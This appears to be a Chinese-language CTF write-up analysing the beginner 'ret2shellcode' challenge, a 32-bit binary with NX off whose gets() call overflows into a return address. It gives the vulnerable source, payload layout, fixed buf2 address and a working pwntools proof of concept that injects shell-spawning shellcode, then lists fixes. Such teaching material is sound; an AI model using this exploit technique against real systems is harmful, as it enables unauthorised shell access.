# 漏洞分析报告: ret2shellcode

## 基本信息

| 属性 | 值 |
|------|-----|
| 文件名 | ret2shellcode |
| 文件类型 | ELF 32-bit LSB executable, Intel i386 |
| 架构 | i386 (32-bit) |
| NX保护 | ❌ 关闭 (关键!) |

## 保护机制

| 保护 | 状态 | 影响 |
|------|------|------|
| Stack Canary | ❌ 关闭 | 可直接覆盖返回地址 |
| NX | ❌ 关闭 | **栈和数据段可执行** |
| PIE | ❌ 关闭 | 地址固定 |
| RELRO | Partial | - |

## 漏洞详情

### 漏洞类型
**ret2shellcode** - 返回到注入的shellcode执行

### 源代码分析
```c
char buf2[100];  // 全局变量, 在.bss段

int main(void) {
    char buf[100];
    printf("No system for you this time !!!\n");
    gets(buf);           // ← 漏洞点1: 栈溢出
    strncpy(buf2, buf, 100);  // ← 漏洞点2: 复制到buf2
    printf("bye bye ~");
    return 0;
}
```

### 利用条件
1. NX保护关闭 → 可以在数据段执行代码
2. buf2在.bss段, 地址固定 (0x0804a080)
3. gets()允许溢出覆盖返回地址

### 执行流程
```
1. 输入包含shellcode的数据
2. gets()读取到buf (栈上)
3. strncpy()复制到buf2 (.bss段)
4. 溢出覆盖返回地址为buf2地址
5. 返回时跳转到buf2执行shellcode
```

## 利用方法

### Shellcode选择
使用pwntools生成:
```python
from pwn import *
context.arch = 'i386'
shellcode = asm(shellcraft.sh())
# 长度约23字节
```

### Payload构造
```
[shellcode][padding][buf2地址]
    |         |         |
   23B      89B       4B
```

### PoC代码
```python
from pwn import *

context.arch = 'i386'
p = process('./ret2shellcode')

shellcode = asm(shellcraft.sh())
buf2_addr = 0x0804a080

# shellcode会被复制到buf2
# 然后跳转到buf2执行
payload = shellcode.ljust(112, b'A') + p32(buf2_addr)

p.sendline(payload)
p.interactive()
```

## 关键地址

| 符号 | 地址 | 说明 |
|------|------|------|
| buf2 | 0x0804a080 | shellcode存放位置 |
| main | 0x08048589 | 主函数 |

## 为什么NX关闭很重要?

- NX开启时: 栈和.bss段不可执行, shellcode无法运行
- NX关闭时: 可以在任意可写区域执行代码

## 修复建议

1. 启用NX保护: 编译时使用 `-z noexecstack`
2. 使用安全的输入函数
3. 启用栈保护

## 难度评级

**初级** - 经典的shellcode注入题目
